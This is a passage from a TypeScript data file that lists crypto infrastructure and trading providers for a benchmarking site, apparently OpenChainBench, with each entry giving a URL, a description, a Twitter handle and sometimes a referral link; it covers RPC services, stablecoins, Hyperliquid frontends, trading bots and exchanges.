      "Chainlink Cross-Chain Interoperability Protocol (CCIP) is an enterprise-grade cross-chain messaging network operated by the Chainlink Decentralized Oracle Network (DON). CCIP waits for source-chain finality before its DON commits a merkle root, then a Risk Management Network (RMN) independently verifies before destination execution. Powers production integrations at Aave, SWIFT, and multiple institutional token bridges. Live on Ethereum, all major L2s, Avalanche, BNB, Polygon, and Solana.",
    twitter: "@chainlink",
  },
  infura: {
    url: "https://www.infura.io",
    description:
      "RPC infrastructure by Consensys, now part of the MetaMask Developer platform. Keyed endpoints across 40+ networks; free tier meters 3M credits per day.",
    twitter: "@infura_io",
  },
  ankr: {
    url: "https://www.ankr.com/rpc/",
    description:
      "Multi-chain RPC service covering 65+ chains on the freemium tier. One API key across chains; some networks are premium-gated.",
    twitter: "@ankr",
  },
  chainstack: {
    url: "https://chainstack.com",
    referralUrl: "https://chainstack.referral-factory.com/uEaQLKh1",
    description:
      "Managed blockchain node platform. Deploys dedicated Global Nodes per chain with keyed HTTPS/WSS endpoints; free plan includes one node and 3M requests per month.",
    twitter: "@ChainstackHQ",
  },
  publicnode: {
    url: "https://www.publicnode.com",
    description:
      "Public no-key RPC service operated by Allnodes covering 70+ chains. JSON-RPC and WebSocket endpoints with archive support on most networks.",
    twitter: "@AllnodesHQ",
  },
  drpc: {
    url: "https://drpc.org",
    description:
      "Decentralized RPC mesh routing requests across third-party node providers with consensus checks. Free public tier plus higher-tier authenticated access.",
    twitter: "@drpcorg",
  },
  "1rpc": {
    url: "https://1rpc.io",
    description:
      "Privacy-preserving public RPC by Automata Network. Strips client metadata before forwarding to upstream node operators; load-balanced across providers.",
    twitter: "@1RPC_io",
  },
  meowrpc: {
    url: "https://meowrpc.com",
    description:
      "Free public RPC service covering Ethereum, Base, Arbitrum, Optimism and other EVM chains. No registration required, modest rate limits per IP.",
  },
  flashbots: {
    url: "https://rpc.flashbots.net",
    description:
      "Flashbots Protect RPC sends transactions through a private mempool, shielding them from sandwich attacks. Read calls go to a standard Ethereum node behind the proxy.",
    twitter: "@flashbots",
  },
  cloudflare: {
    url: "https://www.cloudflare.com/products/web3/",
    description:
      "Cloudflare's public Ethereum gateway. Recently switched to a permissioned mode for many JSON-RPC methods, returning `-32046 Cannot fulfill request` for most endpoints.",
    twitter: "@Cloudflare",
  },
  "robinhood-official": {
    url: "https://docs.robinhood.com/chain/connecting",
    description:
      "Robinhood Chain's public RPC (rpc.mainnet.chain.robinhood.com), operated by Robinhood. Free and no-key, documented as rate limited and intended for wallet connectivity and testing: no throughput guarantee, no archive, no SLA.",
    twitter: "@RobinhoodApp",
    parent: "robinhood",
  },
  "arc-official": {
    url: "https://docs.arc.network",
    description:
      "Arc's public mainnet RPC (rpc.mainnet.arc.io), operated by Circle for the USDC-gas Layer 1 (chain id 5042, mainnet 2026-09-16). No-key access; production traffic is pointed at the listed node providers (Alchemy, Blockdaemon, dRPC, Quicknode).",
    twitter: "@arc",
  },
  "base-official": {
    url: "https://mainnet.base.org",
    description:
      "Official Base public RPC operated by the Base team (Coinbase). No-key access for read methods; documented as best-effort with rate limits.",
    twitter: "@base",
    parent: "base",
  },
  binance: {
    url: "https://www.binance.com",
    description:
      "Binance appears twice on OpenChainBench: the official BNB Chain RPC endpoints it operates (`bsc-dataseed1.binance.org` and siblings, round-robin) and Binance Wallet, its self-custody Web3 wallet, whose in-app swap routes through one router contract on BNB Chain, Ethereum and Base and settles on on-chain pools.",
    twitter: "@binance",
  },
  tenderly: {
    url: "https://tenderly.co",
    description:
      "Tenderly's public gateway exposes a no-key JSON-RPC endpoint per chain at `gateway.tenderly.co/public/<slug>`. Covers Ethereum, Polygon, Arbitrum, Optimism, Base, Avalanche, Linea, Scroll and Mantle. The same Tenderly platform behind the keyed Web3 dev suite.",
    twitter: "@TenderlyApp",
  },
  nodies: {
    url: "https://nodies.app",
    description:
      "Nodies is the surviving public-RPC frontend for POKT Network's decentralized infrastructure. Per-chain subdomains like `eth-pokt.nodies.app`, `polygon-pokt.nodies.app`, `arb-pokt.nodies.app`. Covers most major EVM chains no-key.",
    twitter: "@nodies_app",
  },
  lava: {
    url: "https://www.lavanet.xyz",
    description:
      "Lava Network is a decentralized RPC mesh with permissionless validators. Public no-key endpoints work for Ethereum (`eth1.lava.build`) and Arbitrum (`arb1.lava.build`); other chains require an account-issued key.",
    twitter: "@lavanetxyz",
  },
  merkle: {
    url: "https://merkle.io",
    description:
      "Merkle exposes per-chain RPC subdomains (`eth.merkle.io`, `base.merkle.io`, `bsc.merkle.io`). Stable on Base + BSC for no-key benchmarking; Ethereum is fronted by an aggressive Cloudflare bot filter (20-minute lockout after a single request) so we exclude it from the leaderboard.",
    twitter: "@merkle_xyz",
  },
  "arbitrum-official": {
    url: "https://docs.arbitrum.io/build-decentralized-apps/reference/node-providers",
    description:
      "Arbitrum Foundation's public RPC endpoint at `arb1.arbitrum.io/rpc`. Best-effort, rate-limited, intended for dev access. Production dapps are expected to use a keyed provider.",
    twitter: "@arbitrum",
    parent: "arbitrum",
  },
  "optimism-official": {
    url: "https://docs.optimism.io/builders/tools/build/node-providers",
    description:
      "Optimism Foundation's public RPC endpoint at `mainnet.optimism.io`. Best-effort, rate-limited, intended as a fallback. The Foundation recommends keyed providers for production load.",
    twitter: "@Optimism",
    parent: "optimism",
  },
  "avalanche-official": {
    url: "https://docs.avax.network/dapps/rpc-providers",
    description:
      "Ava Labs' public C-Chain RPC at `api.avax.network/ext/bc/C/rpc`. Best-effort, capped per IP. Production dapps usually graduate to keyed providers (Ankr, BlockDaemon, GetBlock).",
    twitter: "@avax",
    parent: "avalanche",
  },

  // ─── Gas oracles ──────────────────────────────────────────────
  "publicnode-feehistory": {
    url: "https://www.publicnode.com",
    description:
      "Gas predictor that wraps the canonical eth_feeHistory JSON-RPC method against PublicNode's Ethereum endpoint. Returns reward percentiles directly from the EIP-1559 spec implementation; no proprietary model.",
    twitter: "@AllnodesHQ",
    parent: "publicnode",
  },
  owlracle: {
    url: "https://owlracle.info",
    description:
      "Multi-oracle gas aggregator across Ethereum, BNB Chain, Polygon and other EVM chains. Free tier 100 requests/hour, 1000/h with a free API key. Recommendation aggregates several upstream oracles into a single tier value.",
    twitter: "@owlracle",
  },
  etherscan: {
    url: "https://etherscan.io/gastracker",
    description:
      "Most-visited Ethereum gas tracker on the web, operated by Etherscan. The v2 gastracker API exposes Safe / Propose / Fast tiers; the legacy single-price shape predates EIP-1559's per-tier priority-fee model.",
    twitter: "@etherscan",
  },

  // ─── Stablecoin issuers (appearing as providers in peg bench) ─
  usdc: {
    url: "https://www.circle.com/usdc",
    description:
      "Circle's USD-redeemed stablecoin, audited and backed by short-duration Treasuries and same-day USD cash. Same-day primary-market redemption with US banks is the structural anchor for the peg.",
    twitter: "@circle",
  },
  usdt: {
    url: "https://tether.to",
    description:
      "Tether's USD-pegged stablecoin, the dominant pair currency on most non-US crypto venues. Primary-market redemption is slower than USDC; secondary-market peg carries a premium during risk-on minutes.",
    twitter: "@Tether_to",
  },
  pyusd: {
    url: "https://www.paxos.com/assets/pyusd",
    description:
      "PayPal USD (PYUSD) is PayPal's US dollar stablecoin, issued by Paxos and redeemable 1:1 for US dollars. Paxos holds the reserves in dollar deposits, US Treasuries and cash equivalents, and publishes a reserve report every month.",
    twitter: "@Paxos",
    docs: "https://docs.paxos.com/stablecoin/pyusd",
  },
  usdg: {
    url: "https://globaldollar.com",
    description:
      "Global Dollar (USDG) is a US dollar stablecoin issued by Paxos from Singapore and the EU, redeemable 1:1 for US dollars. Paxos publishes a reserve report every month.",
    twitter: "@global_dollar",
    docs: "https://docs.paxos.com/stablecoin/usdg",
  },
  usdp: {
    url: "https://www.paxos.com/assets/usdp",
    description:
      "Pax Dollar (USDP) is Paxos's own US dollar stablecoin, redeemable 1:1 for US dollars. Paxos holds the reserves in cash and cash equivalents, and publishes a reserve report every month.",
    twitter: "@Paxos",
    docs: "https://docs.paxos.com/stablecoin/usdp",
  },
  dai: {
    url: "https://makerdao.com",
    description:
      "MakerDAO's overcollateralized stablecoin (now Sky's USDS legacy version). CEX coverage is essentially dead in 2026; the only honest live peg signal is on-chain via Curve 3pool's get_dy.",
    twitter: "@MakerDAO",
  },
  fdusd: {
    url: "https://firstdigitallabs.com",
    description:
      "First Digital USD, Hong Kong-issued stablecoin backed 1:1 by USD reserves. Primary depth lives on Binance USDT-quoted FDUSDUSDT; USD-quoted venues offer negligible volume.",
    twitter: "@firstdigitallabs",
  },
  usde: {
    url: "https://ethena.fi",
    description:
      "Ethena's synthetic dollar anchored by a delta-neutral basis trade on perpetual futures. Flashed to $0.65 on Binance USDEUSDT during the October 10 2025 liquidation cascade.",
    twitter: "@ethena_labs",
  },

  // ─── Buyback audit (bench 018) ─────────────────────────────────
  sky: {
    url: "https://sky.money",
    description:
      "Rebrand of MakerDAO around USDS and SKY. Smart Burn Engine routes protocol surplus to buy and burn SKY against USDS on Uniswap v2.",
    twitter: "@SkyEcosystem",
  },

  // ─── Oracle deviation pairs (bench 025) ───────────────────────
  // Each "provider" in oracle-deviation is a USD trading pair. The entry
  // describes the underlying asset that the cross-oracle deviation
  // benchmark is measured against. Logos alias to the chain/asset image
  // in `lib/logo-manifest.ts`.
  "btc-usd": {
    url: "https://bitcoin.org",
    description:
      "Bitcoin, the first proof-of-work cryptocurrency. Treated as digital gold and the primary store-of-value asset across crypto markets.",
    twitter: "@Bitcoin",
  },
  "eth-usd": {
    url: "https://ethereum.org",
    description:
      "Ethereum, a proof-of-stake smart contract platform. Settlement layer for most DeFi, stablecoins, and L2 rollups; often called the world computer.",
    twitter: "@ethereum",
  },
  "sol-usd": {
    url: "https://solana.com",
    description:
      "Solana, a high-throughput monolithic L1 using proof-of-history with proof-of-stake. Low-latency execution layer for trading, payments, and consumer apps.",
    twitter: "@solana",
  },
  "bnb-usd": {
    url: "https://www.bnbchain.org",
    description:
      "BNB, the native asset of BNB Chain and Binance ecosystem. Used for gas on BNB Smart Chain and fee discounts on Binance exchange.",
    twitter: "@BNBCHAIN",
  },
  "xrp-usd": {
    url: "https://ripple.com/xrp",
    description:
      "XRP, the native asset of the XRP Ledger. Used for cross-border payments and liquidity bridging within the Ripple Labs ecosystem.",
    twitter: "@Ripple",
  },
  "ada-usd": {
    url: "https://cardano.org",
    description:
      "Cardano native token. PoS L1 using Ouroboros consensus, Haskell-based smart contracts via Plutus. ADA used for staking and fees.",
    twitter: "@Cardano",
  },
  "doge-usd": {
    url: "https://dogecoin.com",
    description:
      "Dogecoin native coin. Litecoin-derived PoW chain originating as a meme, widely used for tipping and small-value payments.",
    twitter: "@dogecoin",
  },
  "avax-usd": {
    url: "https://www.avax.network",
    description:
      "Avalanche native token. PoS L1 using Snowman consensus with a subnet architecture for app-specific chains. AVAX pays fees and secures the network.",
    twitter: "@avax",
  },
  "link-usd": {
    url: "https://chain.link",
    description:
      "Chainlink token. Powers a decentralized oracle network providing offchain data and compute, used for node payments and staking.",
    twitter: "@chainlink",
  },
  "matic-usd": {
    url: "https://polygon.technology",
    description:
      "Polygon ecosystem token, renamed from MATIC to POL in September 2024. Gas and staking asset across Polygon PoS and the AggLayer stack.",
    twitter: "@0xPolygon",
  },

  // ─── Hyperliquid frontends (bench № 030) ─────────────────────────
  "phantom-perps": {
    url: "https://phantom.app",
    description:
      "Phantom is a multi-chain crypto wallet on Solana, Ethereum, and Bitcoin; its Hyperliquid perps tab routes orders with a registered builder code so users trade Hyperliquid directly from the wallet UI.",
    twitter: "@phantom",
  },
  axiom: {
    url: "https://axiom.trade",
    referralUrl: "https://axiom.trade/@opchbench",
    description:
      "Axiom is a Solana-native trading terminal expanding to Hyperliquid perps with a registered builder code, focused on advanced order types and pro-trader UX.",
    twitter: "@AxiomExchange",
  },
  "pvp-trade": {
    url: "https://pvp.trade",
    description:
      "pvp.trade runs social PvP trading rooms on Hyperliquid where friends bet against each other on perp positions, with a registered builder code on every routed order.",
    twitter: "@pvptrade",
  },
  insilico: {
    url: "https://insilicoterminal.com",
    description:
      "Insilico Terminal is an institutional trading workstation for Hyperliquid perps, with risk controls, order ladders, and a registered builder code for attribution.",
    twitter: "@InsilicoFinance",
  },
  defiapp: {
    url: "https://defi.app",
    description:
      "Defiapp is a cross-chain DeFi front-end that routes Hyperliquid perps orders via a registered builder code, exposing Hyperliquid alongside spot and bridge flows in one UI.",
    twitter: "@defidotapp",
  },
  metamask: {
    url: "https://metamask.io",
    description:
      "MetaMask is the largest self-custody EVM wallet; its Hyperliquid integration routes perps orders through a registered builder code so users can trade Hyperliquid from within the wallet.",
    twitter: "@MetaMask",
  },
  dexari: {
    url: "https://dexari.com",
    description:
      "Dexari is a pro trading UI for Hyperliquid perps focused on power users; orders carry a registered builder code for on-chain attribution.",
    twitter: "@DexariDotCom",
  },
  okto: {
    url: "https://okto.tech",
    description:
      "Okto is a self-custody multi-chain wallet by Coinswitch with a Hyperliquid perps integration that routes orders through a registered builder code.",
    twitter: "@okto_web3",
  },
  "vectorial-data-terminal": {
    url: "https://terminal.vectorialdata.com",
    description:
      "Vectorial Data Terminal is a browser-based, self-custodial Hyperliquid terminal, including HIP-3 markets, that attaches its registered builder code to every routed order.",
    twitter: "@VectorialData",
  },
  entropy: {
    url: "https://entropy.io",
    description:
      "EntropyIO is a Hyperliquid frontend that attaches its registered builder code to every routed order, on native markets and on HIP-3 markets including its own io dex.",
  },

  // ─── Hyperliquid frontends registry expansion 8 → 60 (DefiLlama sync) ───
  "trust-wallet": {
    url: "https://trustwallet.com",
    description:
      "Trust Wallet is a 220M user self custody mobile wallet that ships a native Hyperliquid perps tab routing orders with a registered builder code from inside the app.",
    twitter: "@TrustWallet",
  },
  sushi: {
    url: "https://www.sushi.com",
    description:
      "Sushi is a multichain DEX and router. Its keyless swap API quotes across the chains measured here, Robinhood Chain included, where it is one of five sources that answer. Separately, the Sushi Perps v2 frontend routes orders into the Hyperliquid orderbook via a builder code, layering Sushi points incentives on top.",
    twitter: "@SushiSwap",
  },
  dreamcash: {
    url: "https://dreamcash.xyz",
    description:
      "Dreamcash is a mobile trading app for crypto, perps and HIP 3 RWAs that fronts Hyperliquid execution with a registered builder code and points rewards.",
    twitter: "@Dreamcash",
  },
  "based-app": {
    url: "https://basedapp.io",
    description:
      "Based is a Hyperliquid super app combining perps, prediction markets and a Visa card; one of the top builders by perp volume on Hyperliquid, running its own Builder on Builder program.",
    twitter: "@basedappHQ",
  },
  perpmate: {
    url: "https://perpmate.com",
    description:
      "Perpmate is an AI Telegram bot and web dashboard for one tap cross chain Hyperliquid perp trading, parsing natural language orders and executing via a registered builder code.",
    twitter: "@perpmate",
  },
  arena: {
    url: "https://arena.social",
    description:
      "The Arena is an Avalanche based SocialFi app whose Arena perps feature routes orders to Hyperliquid and exposes copy trading of those positions, using a registered builder code.",
    twitter: "@TheArenaApp",
  },
  minaraai: {
    url: "https://minara.ai",
    description:
      "Minara is an AI agent for trading that executes Hyperliquid perps via Copilot signal assisted or Autopilot automated modes, routing orders with a registered builder code.",
    twitter: "@minara__ai",
  },
  apexliquid: {
    url: "https://apexliquid.io",
    description:
      "ApexLiquid is a Telegram bot and smart wallet that auto copies on chain smart money traders on Hyperliquid in roughly one second, routing mirrored fills via a registered builder code.",
    twitter: "@Apexliquid_bot",
  },
  coin98: {
    url: "https://coin98.com",
    description:
      "Coin98 is a multi chain wallet super app whose perpetuals interface aggregates Hyperliquid alongside GMX and other venues, routing Hyperliquid fills via a registered builder code.",
    twitter: "@coin98_wallet",
  },
  coinpilot: {
    url: "https://coinpilot.com",
    description:
      "Coinpilot is a non custodial mobile copy trading app that mirrors top Hyperliquid traders' perp positions in real time using a registered builder code.",
    twitter: "@trycoinpilot",
  },
  echosync: {
    description:
      "EchoSync is a copy trading platform for Hyperliquid and Aster that replicates top traders' perp positions with configurable ratios, executing via a registered builder code.",
    twitter: "@echosync",
  },
  phantom: {
    url: "https://phantom.com",
    description:
      "Phantom is a multi-chain wallet (Solana, Ethereum, Base, Bitcoin) whose in-wallet swap routes through Jupiter or its own router and takes a 0.85 % fee on each trade.",
    twitter: "@phantom",
  },
  fomo: {
    url: "https://fomo.family",
    referralUrl: "https://fomo.family/r/FlorentTppnr",
    description:
      "FOMO is a multi-chain trading app (Solana, Base, BNB Chain, and more) for memecoins and perps. It provides social copy-trading, onchain signals, and routes swaps through pump.fun, Raydium, and other DEX pools.",
    twitter: "@tryfomo",
  },
  "fomo-mobula": {
    url: "https://fomo.family",
    referralUrl: "https://fomo.family/r/FlorentTppnr",
    description:
      "FOMO \u00b7 Mobula is FOMO's cross-chain route through Mobula rather than Relay, published as its own row because the two bridges differ in fee and in speed and averaging them would describe neither. The user deposits USDC on Solana, Mobula's solver buys the token on the destination chain and delivers it, and both legs state the same intent id so the pair is exact rather than matched by amount.",
    twitter: "@tryfomo",
  },
  "pump-bridge": {
    url: "https://pump.fun",
    description:
      "Pump Bridge is pump.fun's own cross-chain route, live since 28 September 2026 and the default in its app since 7 October 2026. A Solana program takes the deposit and routers on BNB Chain, Base, Arc, Robinhood Chain, MegaETH and X Layer buy the token and forward it to the user. It replaced Relay, which pump used before.",
    twitter: "@pumpdotfun",
  },
  "pump-fun": {
    url: "https://pump.fun",
    referralUrl: "https://pump.fun/u/SweetNearSlicer",
    description:
      "pump.fun is the leading Solana memecoin launchpad. Tokens start on a bonding curve and graduate to PumpSwap (pump.fun's native AMM, launched March 2025) when the curve completes.",
    twitter: "@pumpdotfun",
  },
  pumpswap: {
    url: "https://pump.fun",
    description:
      "PumpSwap is pump.fun's constant-product AMM where tokens migrate after graduating from the bonding curve. Launched March 2025, it uses a tiered fee schedule (LP, protocol, and creator shares) that varies by pool parameters. It surged to over $500M daily volume in August 2026 after pump.fun reduced bonding-curve trading fees.",
    twitter: "@pumpdotfun",
  },
  photon: {
    url: "https://photon-sol.tinyastro.io",
    description:
      "Photon is a Solana trading terminal targeting advanced traders with fast token sniping, smart-money wallet tracking, and direct DEX routing. It charges a per-trade platform fee on swap volume.",
    twitter: "@photon_sol",
  },
  padre: {
    url: "https://trade.padre.gg",
    description:
      "Padre is a multichain trading terminal, now presented as Terminal: trade.padre.gg titles itself \"Terminal | Your Edge in Memecoin Trading\". It routes on Solana, Robinhood Chain, BNB Chain, Base and Arc, and carries the highest observed take rate in the terminal cohort at about 1.1%.",
    twitter: "@TradingTerminal",
  },
  basedbot: {
    url: "https://basedbot.app",
    description:
      "BasedBot is a trading bot whose flow is almost entirely on Robinhood Chain, with routing on BNB Chain, Base, Ethereum, Arc, HyperEVM and Avalanche and very little on Solana. Not to be confused with Based App, the Hyperliquid frontend tracked separately.",
    twitter: "@BasedBot",
  },
  trojan: {
    description:
      "Trojan is a Telegram trading bot for Solana memecoins. It provides fast sniping, copy trading, limit orders and MEV protection, charging a 0.9% fee per trade routed through pump.fun and Raydium pools.",
    twitter: "@solana_trojan",
  },
  gmgn: {
    url: "https://gmgn.ai",
    referralUrl: "https://gmgn.ai/?ref=hPVZNMvJ",
    description:
      "GMGN is a Solana and EVM memecoin trading terminal combining wallet tracking, smart money copy trading and a Telegram bot. It routes swaps through pump.fun and DEX pools with a configurable slippage and fee.",
    twitter: "@gmgnai",
  },
  bullx: {
    url: "https://bullx.io",
    description:
      "BullX is a multi-chain trading terminal for memecoins supporting Solana, Ethereum, Base and other EVM chains. It provides token sniping, copy trading, and limit orders with a per-trade platform fee.",
    twitter: "@bullx_io",
  },

  // ─── Crypto trading apps — iOS App Store ratings (bench № 202) ─────────
  moonshot: {
    url: "https://moonshot.money",
    description:
      "Moonshot is a mobile-first app for buying and selling Solana memecoins via debit card or Apple Pay, targeting retail users who want a CEX-like onboarding experience for onchain tokens.",
    twitter: "@moonshotapp",
  },
  "nova-markets": {
    url: "https://nova.markets",
    description:
      "Nova routes perpetual trades to Hyperliquid under its own builder code and also runs a venue on Arbitrum. The Arbitrum contract's proxy bytecode is byte-identical to the Gains Network diamond, so that side is a Gains deployment with USDC collateral and leverage from 1.1x to 200x; its docs list one market trading, HYPE/USD. On OpenChainBench as a Hyperliquid builder row only: the fees its builder code collected on the last complete UTC day, from the same public fills feed as the other frontends.",
    twitter: "@novadotmarkets",
  },
  "coinbase-international": {
    url: "https://international.coinbase.com",
    description:
      "Coinbase International Exchange, the non-US derivatives venue of Coinbase (Bermuda, BMA-licensed), with perpetual futures for institutional and eligible retail clients outside the United States. It was a funding reference row on OpenChainBench until 21 October 2026 and is no longer benchmarked: its BTC, ETH and SOL perpetuals settled their last funding on 1 October 2026 and report zero notional volume on 24h, daily and 30 day windows, so there was no live rate left to compare.",
    twitter: "@CoinbaseIntExch",
  },
  coinbase: {
    url: "https://www.coinbase.com",
    description:
      "Coinbase is the largest US-regulated centralized exchange, publicly listed on Nasdaq (COIN). It offers spot trading, staking, and a self-custody wallet, primarily targeting retail investors in the United States.",
    twitter: "@coinbase",
  },
  kraken: {
    url: "https://www.kraken.com",
    description:
      "Kraken is a US-registered centralized exchange founded in 2011, offering spot, margin and futures trading across 300+ assets with a strong reputation for security and regulatory compliance.",
    twitter: "@krakenfx",
  },
  "binance-us": {
    url: "https://www.binance.us",
    description:
      "Binance.US is the US-regulated affiliate of Binance, operating under FinCEN MSB registration. It offers spot trading for US customers on a subset of the global Binance order book.",
    twitter: "@BinanceUS",
  },
  robinhood: {
    url: "https://robinhood.com",
    description:
      "Robinhood is a US commission-free investing app with 25M+ funded accounts. It added crypto trading in 2018, launched its own L2 chain (Robinhood Chain) in 2025, and is the #1 most-reviewed financial app on the US App Store with nearly 5 million ratings.",
    twitter: "@RobinhoodApp",
  },
  cryptocom: {
    url: "https://crypto.com",
    description:
      "Crypto.com is a Singapore-headquartered centralized exchange serving 100M+ users globally. The app offers spot and derivatives trading, a Visa card, DeFi wallet and staking, making it one of the most feature-complete crypto super apps on iOS.",
    twitter: "@cryptocom",
  },
  maestro: {
    url: "https://maestrobots.com",
    description:
      "Maestro is a suite of Telegram trading bots for DeFi (Sniper, Wallet, Whale and Buy) used on Solana, Ethereum, BNB Chain and Base. It charges a 1% fee on each sniped buy.",
    twitter: "@MaestroBots",
  },
  dextrabot: {
    url: "https://dextrabot.com",
    description:
      "Dextrabot is a copy trading platform and Telegram bot that discovers, analyzes and auto copies top Hyperliquid perp wallets, routing orders via a registered builder code.",
    twitter: "@dextrabot",
  },
  kinto: {
    description:
      "Kinto was a non custodial smart wallet modular exchange that routed perps trading into Hyperliquid via a registered builder code. The project announced its shutdown in September 2025; its builder address remains on chain.",
    twitter: "@KintoXYZ",
  },
  hypersignals: {
    url: "https://hypersignals.ai",
    description:
      "HyperSignals (formerly Nomy) is a social and copy trading platform with trader analytics built on Hyperliquid, executing perp orders via a registered builder code.",
    twitter: "@HyperSignals_ai",
  },
  ccxt: {
    url: "https://ccxt.com",
    description:
      "CCXT is the open source multi exchange trading library. Its Hyperliquid integration attaches the CCXT builder code to orders by default, making it one of the largest programmatic flow routers on Hyperliquid.",
    twitter: "@ccxt_official",
  },
  splash: {
    url: "https://splashwallet.xyz",
    description:
      "Splash is a self custodial iOS wallet built for trading Hyperliquid perps from mobile, routing orders via a registered builder code.",
    twitter: "@splashOS",
  },
  vooi: {
    url: "https://vooi.io",
    description:
      "VOOI is a cross chain perp DEX aggregator with gasless unified balances that charges a small builder fee on orders routed into Hyperliquid.",
    twitter: "@vooi_io",
  },
  hyperx: {
    url: "https://hyperx.trade",
    description:
      "HyperX is a Hyperliquid copy trading and smart money analytics platform with a web dashboard and Telegram bot, executing via a registered builder code.",
    twitter: "@hyperx_trade",
  },
  miracle: {
    url: "https://miracletrade.com",
    description:
      "Miracle is a mobile native multi venue perps app (Hyperliquid, Extended, Nado) with unified balances and lossback on liquidations, routing Hyperliquid orders via a registered builder code.",
    twitter: "@miracletrade",
  },
  xbit: {
    url: "https://xbit.com",
    description:
      "XBIT is a decentralized aggregated trading platform with embedded wallets whose perp orders route into Hyperliquid via a registered builder code.",
    twitter: "@XBITDEX",
  },
  "tuleep-trade": {
    url: "https://www.proliquid.xyz",
    description:
      "Proliquid is a multi-venue crypto trading terminal for Hyperliquid, RISEx, Lighter, Extended, Binance, Bybit, OKX and BloFin, with keys kept on the user's device; its Hyperliquid orders carry a registered builder code starting at 2 bps.",
    twitter: "@proliquid_xyz",
  },
  "aura-money": {
    url: "https://aura.money",
    description:
      "Aura is a mobile first app for trading Hyperliquid perps, spot and HIP 3 markets plus Polymarket predictions, with social groups, routing orders via a registered builder code.",
    twitter: "@auramoney",
  },
  "cro-trade": {
    url: "https://cro.trade",
    description:
      "cro.trade is a Cronos ecosystem trading app whose perps trading routes through Hyperliquid via a registered builder code.",
    twitter: "@crotrade",
  },
  owlyfi: {
    url: "https://owly.fi",
    description:
      "Owly.fi is a non custodial AI powered copy trading and asset management terminal on Hyperliquid, executing perp orders via a registered builder code.",
    twitter: "@owlyfi",
  },
  goodcryptox: {
    url: "https://goodcrypto.app",
    description:
      "goodcryptoX is a multi exchange DEX trading bot platform (grid, DCA, copy trading) that charges a Hyperliquid builder fee on perp trades.",
    twitter: "@GoodCryptoApp",
  },
  "origami-tech": {
    url: "https://origami.tech",
    description:
      "Origami Tech is a cloud trading bot terminal automating spot and perps across CEXes and Hyperliquid, including HIP 3 markets, via a registered builder code.",
    twitter: "@origamitech_",
  },
  cwallet: {
    url: "https://cwallet.com",
    description:
      "Cwallet is a multi chain wallet offering spot and futures trading positioned as a gateway to Hyperliquid markets, routing perp orders via a registered builder code.",
    twitter: "@CwalletOfficial",
  },
  onchaincc: {
    url: "https://onchain.cc",
    description:
      "Onchain.cc is a Bitso built self custodial trading terminal aggregating spot, memecoins and perps; its perpetuals execute on Hyperliquid via a registered builder code.",
    twitter: "@Onchaincc",
  },
  "kucoin-web3": {
    url: "https://www.kucoin.com/web3",
    description:
      "KuCoin Web3 Wallet is KuCoin's self custody wallet with native in wallet perps routed through Hyperliquid, including HIP 3 markets.",
    twitter: "@KuCoin_Web3",
  },
  vergex: {
    url: "https://vergex.trade",
    description:
      "VergeX is an AI trading layer built on the open source NoFx engine, running automated strategies on exchanges including Hyperliquid via a registered builder code.",
    twitter: "@vergex_ai",
  },
  nansen: {
    url: "https://www.nansen.ai",
    description:
      "Nansen is the onchain analytics platform; its perps trading product routes orders into Hyperliquid and earns builder fees under the NSN builder code.",
    twitter: "@nansen_ai",
  },
  gemwallet: {
    url: "https://gemwallet.com",
    description:
      "Gem Wallet is a multichain self custody mobile wallet with a built in Trade Perpetuals section that routes orders directly into Hyperliquid via a registered builder code.",
    twitter: "@GemWalletApp",
  },
  "gtr-trade": {
    url: "https://gtr.trade",
    description:
      "GTR.Trade is a self custodial mobile perps trading terminal for crypto, memecoins and RWA perps that routes orders into Hyperliquid using a registered builder code.",
    twitter: "@GTRTrade",
  },
  hyprearn: {
    url: "https://hyprearn.com",
    description:
      "HyprEarn is an AI assistant for Hyperliquid perps that generates one click trade setups across Hyperliquid pairs and HIP 3 markets, executed via a registered builder code.",
    twitter: "@HyprEarn",
  },
  "legend-trade": {
    url: "https://www.legend.trade",
    description:
      "Legend is a social and gamified perp trading platform that lets users discover and copy top Hyperliquid traders, routing fills via a registered builder code.",
    twitter: "@legendtrade",
  },
  katoshi: {
    url: "https://katoshi.ai",
    description:
      "Trading automation engine for Hyperliquid offering bots, scripting, MCP and API tooling with 19 endpoints for strategy execution.",
    twitter: "@KatoshiAI",
  },
  metascalp: {
    url: "https://metascalp.io",
    description:
      "Free Windows desktop scalping terminal aggregating 14+ exchanges including Hyperliquid with order book, cluster, and tape analysis.",
    twitter: "@metascalp",
  },
  moontrader: {
    url: "https://www.moontrader.com",
    description:
      "Pro crypto trading terminal for HFT, scalping, and algo strategies across Binance, Bybit, OKX, and Hyperliquid.",
    twitter: "@MoonTrader_io",
  },
  onekey: {
    url: "https://onekey.so",
    description:
      "Open source hardware and software wallet with native OneKey Perps integration for trading Hyperliquid perpetuals from any device.",
    twitter: "@OneKeyHQ",
  },
  pear: {
    url: "https://www.pear.garden",
    description:
      "DeFi native pair trading terminal enabling one click long short ratio trades on top of Hyperliquid, GMX, and SYMMIO.",
    twitter: "@pear_protocol",
  },
  rabby: {
    url: "https://rabby.io",
    description:
      "Open source EVM browser wallet with built in Rabby Perps powered by Hyperliquid for in wallet perpetual futures trading.",
    twitter: "@Rabby_io",
  },
  "ranger-finance": {
    url: "https://ranger.finance",
    description:
      "Solana's first perps DEX aggregator with smart order routing across Drift, Jupiter, Flash, and Hyperliquid via cross chain relayers.",
    twitter: "@ranger_finance",
  },
  senpi: {
    url: "https://www.senpi.ai",
    description:
      "Personal AI trading agent platform for Hyperliquid letting users deploy non custodial autonomous bots controlled via Telegram chat.",
    twitter: "@senpi_ai",
  },
  superx: {
    description:
      "Hyperliquid trading dashboard and Telegram bot offering discretionary perps trading and copy trading from curated vaults and wallets.",
    twitter: "@trysuper_",
  },
  supurr: {
    url: "https://supurr.app",
    description:
      "Short dated options protocol on Hyperliquid offering Up Down binary contracts with fixed max loss.",
    twitter: "@supurr_app",
  },
  unigox: {
    url: "https://www.unigox.com",
    description:
      "Fiat to crypto P2P onramp covering 40+ local payment rails with a gasless non custodial wallet and Hyperliquid perps integration.",
    twitter: "@Unigox_global",
  },
  // ─── Fiat on-ramps (bench 262 fiat-onramp-cost) ─────────────
  moonpay: {
    url: "https://www.moonpay.com",
    description:
      "Fiat to crypto on-ramp with card, bank transfer, Apple Pay and Google Pay rails. Quotes through a publishable-key buy_quote API; pricing is resolved from the request's IP rather than a country parameter.",
    longDescription:
